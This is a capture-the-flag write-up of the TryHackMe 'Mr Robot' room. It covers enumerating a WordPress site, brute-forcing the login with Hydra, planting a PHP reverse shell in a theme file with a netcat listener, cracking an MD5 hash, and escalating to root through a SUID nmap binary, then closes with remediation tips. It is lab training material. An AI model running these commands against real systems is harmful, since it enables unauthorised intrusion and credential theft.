# 🤖 TryHackMe — Mr Robot

**Difficulty:** Medium  
**OS:** Linux  
**Category:** Web / Linux Privilege Escalation  
**Techniques:** WordPress enumeration, WPScan, Hydra brute-force, Reverse shell, SUID binary exploitation

---

## 📋 Summary

Mr Robot is a themed room based on the TV show. It involves enumerating a WordPress site, brute-forcing credentials, uploading a PHP reverse shell, and escalating privileges via a SUID binary (Nmap).

---

## 🔍 Step 1 — Reconnaissance

```bash
nmap -sV -sC -A <TARGET_IP>
```

**Results:**
```
PORT    STATE  SERVICE  VERSION
22/tcp  closed ssh
80/tcp  open   http     Apache httpd
443/tcp open   ssl/http Apache httpd
```

An interactive website is running. Begin web enumeration.

---

## 🔍 Step 2 — Web Enumeration

Run Gobuster to find hidden directories:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

**Found:**
```
/admin        (301)
/login        (302) → /wp-login.php
/robots.txt   (200)
/wp-content   (301)
```

Check robots.txt:

```
User-agent: *
fsocity.dic
key-1-of-3.txt
```

**Flag 1 found!** Download the wordlist:

```bash
wget http://<TARGET_IP>/fsocity.dic
wget http://<TARGET_IP>/key-1-of-3.txt
```

Sort wordlist (remove duplicates — reduces from 858,160 to 11,451 entries):

```bash
sort -u fsocity.dic > fsocity_sorted.dic
```

---

## 🔐 Step 3 — WordPress Brute Force

Enumerate valid username via WPScan:

```bash
wpscan --url http://<TARGET_IP> --enumerate u
```

**Username found:** `elliot`

Brute-force password with Hydra:

```bash
hydra -l elliot -P fsocity_sorted.dic <TARGET_IP> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:ERROR"
```

**Credentials:** `elliot : ER28-0652`

---

## 💥 Step 4 — Exploitation (Reverse Shell)

Log into WordPress admin panel. Go to:  
**Appearance → Editor → 404.php**

Replace with PHP reverse shell from PentestMonkey:

```php
<?php
set_time_limit(0);
$ip = '<YOUR_IP>';
$port = 4444;
// ... [full reverse shell payload]
?>
```

Set up listener:

```bash
nc -lvnp 4444
```

Trigger the shell:

```bash
curl http://<TARGET_IP>/wp-content/themes/twentyfifteen/404.php
```

Shell received as `daemon`.

---

## 🔑 Step 5 — Flag 2 & Password Hash

```bash
cd /home/robot
ls -la
# key-2-of-3.txt  (no read permission — owned by robot)
# password.raw-md5
cat password.raw-md5
```

**Hash:** `robot:c3fcd3d76192e4007dfb496cca67e13b`

Crack with hashcat:

```bash
hashcat -m 0 c3fcd3d76192e4007dfb496cca67e13b /usr/share/wordlists/rockyou.txt
```

**Cracked:** `abcdefghijklmnopqrstuvwxyz`

Switch user:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
su robot
# password: abcdefghijklmnopqrstuvwxyz
cat key-2-of-3.txt
```

---

## ⬆️ Step 6 — Privilege Escalation (SUID Nmap)

Find SUID binaries:

```bash
find / -perm /4000 2>/dev/null
# /usr/local/bin/nmap
```

Nmap has SUID set. Use interactive mode to escape to root shell:

```bash
nmap --interactive
nmap> !sh
whoami
# root
cat /root/key-3-of-3.txt
```

---

## 🚩 Flags

| Flag | Location |
|------|----------|
| Key 1 | `/key-1-of-3.txt` (via robots.txt) |
| Key 2 | `/home/robot/key-2-of-3.txt` |
| Key 3 | `/root/key-3-of-3.txt` |

---

## 🛡️ Remediation

- Disable XML-RPC if not needed
- Enforce strong password policies on WordPress
- Remove SUID bit from non-essential binaries (`chmod -s /usr/local/bin/nmap`)
- Keep WordPress and all plugins updated